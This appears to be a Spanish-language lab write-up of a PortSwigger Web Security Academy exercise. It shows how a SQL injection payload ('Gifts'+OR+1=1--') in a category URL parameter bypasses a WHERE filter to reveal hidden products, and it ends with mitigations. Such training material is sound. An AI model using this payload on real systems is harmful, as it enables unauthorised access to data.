# SQL injection en la cláusula WHERE para obtener datos ocultos

> 🇬🇧 [English version](en/README.md)


**Plataforma:** PortSwigger Web Security Academy
**Nivel:** Apprentice
**Estado:** ✅ Resuelto
<img width="879" height="113" alt="image" src="https://github.com/user-attachments/assets/6c895680-89c7-450e-aec7-9a6cc4ae595b" />

## Objetivo

La tienda filtra los productos por categoría y solo muestra los que están publicados (`released = 1`). El objetivo es hacer que la aplicación muestre **todos** los productos, incluidos los no publicados.

## Análisis

Al pulsar en una categoría, la URL queda así:

```
/filter?category=Gifts
```

Lo más probable es que el backend construya una consulta parecida a esta:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

El parámetro `category` se mete directamente en la consulta sin sanitizar, así que es inyectable.

## Explotación

1. **Comprobar la inyección:** añadir una comilla simple (`'`) al parámetro `category` provoca un error, lo que confirma que la entrada rompe la consulta SQL.
2. **Payload final:** modificar el parámetro así:

   ```
   /filter?category=Gifts'+OR+1=1--
   ```

3. La consulta resultante queda así:

   ```sql
   SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
   ```

   - `OR 1=1` hace que la condición sea siempre verdadera → devuelve todos los productos de todas las categorías.
   - `--` comenta el resto de la consulta, eliminando el filtro `AND released = 1` → aparecen también los productos ocultos.

4. La página muestra todos los productos y el lab queda resuelto.

## Mitigación

- Usar **consultas parametrizadas / prepared statements** en lugar de concatenar la entrada del usuario.
- Validar la entrada con una lista blanca (por ejemplo, solo categorías válidas).
- Aplicar el principio de mínimo privilegio a la cuenta de la base de datos.
